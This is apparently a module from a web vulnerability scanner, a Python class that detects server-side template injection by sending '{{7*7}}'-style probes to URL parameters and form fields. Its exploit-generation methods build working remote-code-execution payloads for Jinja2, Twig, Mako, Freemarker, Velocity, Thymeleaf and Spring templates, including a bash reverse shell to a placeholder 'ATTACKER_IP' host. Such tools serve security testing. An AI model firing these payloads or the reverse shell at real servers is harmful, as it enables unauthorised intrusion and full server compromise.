import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form

class SSTIScanner(BaseScanner):
    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        if not self.config.ssti:
            return []
        vulns = []
        for url in urls:
            vulns.extend(self._url(url))
        for form in forms:
            vulns.extend(self._form(form))
        return vulns

    def _url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        if not params:
            return vulns

        self.log(f"SSTI → {url[:60]}...")

        for param in params:
            r = self.get(self._inject(url, param, '{{7*7}}'))
            if r and '49' in r.text:
                self.log(f"SSTI: {param}", "vuln")
                vulns.append(Vulnerability(
                    vuln_type=VulnType.SSTI,
                    severity=Severity.CRITICAL,
                    url=url,
                    param=param,
                    payload='{{7*7}}',
                    evidence='49 found in response (7*7 evaluated)',
                    description=f"Server-Side Template Injection in '{param}'",
                    impact="Remote Code Execution. Full server compromise.",
                    remediation="Never pass user input to template engine. Use sandboxed templates.",
                    exploit=self._exploit(url, param),
                    cvss=9.8,
                    confidence=0.95,
                ))
                continue

            r = self.get(self._inject(url, param, '${7*7}'))
            if r and '49' in r.text:
                self.log(f"SSTI: {param}", "vuln")
                vulns.append(Vulnerability(
                    vuln_type=VulnType.SSTI,
                    severity=Severity.CRITICAL,
                    url=url,
                    param=param,
                    payload='${7*7}',
                    evidence='49 found in response',
                    description=f"SSTI (Java/Freemarker) in '{param}'",
                    impact="Remote Code Execution.",
                    remediation="Sanitize template input.",
                    exploit=self._exploit_java(url, param),
                    cvss=9.8,
                    confidence=0.95,
                ))

        return vulns

    def _form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        if not form.fields:
            return vulns

        for field in form.fields:
            if field.field_type not in ('text', 'textarea', 'hidden'):
                continue

            base = {f.name: f.value or 'test' for f in form.fields if f.name}
            data = base.copy()
            data[field.name] = '{{7*7}}'
            
            r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
            if r and '49' in r.text:
                self.log(f"SSTI Form: {field.name}", "vuln")
                vulns.append(Vulnerability(
                    vuln_type=VulnType.SSTI,
                    severity=Severity.CRITICAL,
                    url=form.action,
                    param=field.name,
                    payload='{{7*7}}',
                    evidence='49 found',
                    description=f"SSTI in form field '{field.name}'",
                    impact="RCE",
                    remediation="Never pass user input to templates.",
                    exploit=self._exploit(form.action, field.name),
                    cvss=9.8,
                    confidence=0.95,
                ))

        return vulns

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _exploit(self, url: str, param: str) -> str:
        return f"""# JINJA2 RCE (Python)
{self._inject(url, param, "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}")}

# JINJA2 REVERSE SHELL
{self._inject(url, param, "{{config.__class__.__init__.__globals__['os'].popen('bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\"').read()}}")}

# TWIG RCE (PHP)
{self._inject(url, param, "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}")}

# TORNADO
{self._inject(url, param, "{{% import os %}}{{os.popen('id').read()}}")}

# MAKO
{self._inject(url, param, "${{__import__('os').popen('id').read()}}")}
"""

    def _exploit_java(self, url: str, param: str) -> str:
        return f"""# FREEMARKER RCE
{self._inject(url, param, "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"id\")}}")}

# VELOCITY RCE  
{self._inject(url, param, "#set($rt=$e.class.forName('java.lang.Runtime'))#set($m=$rt.getMethod('getRuntime'))#set($r=$m.invoke(null))$r.exec('id')")}

# THYMELEAF
{self._inject(url, param, "${{T(java.lang.Runtime).getRuntime().exec('id')}}")}

# SPRING EL
{self._inject(url, param, "${{T(java.lang.Runtime).getRuntime().exec('id')}}")}
"""
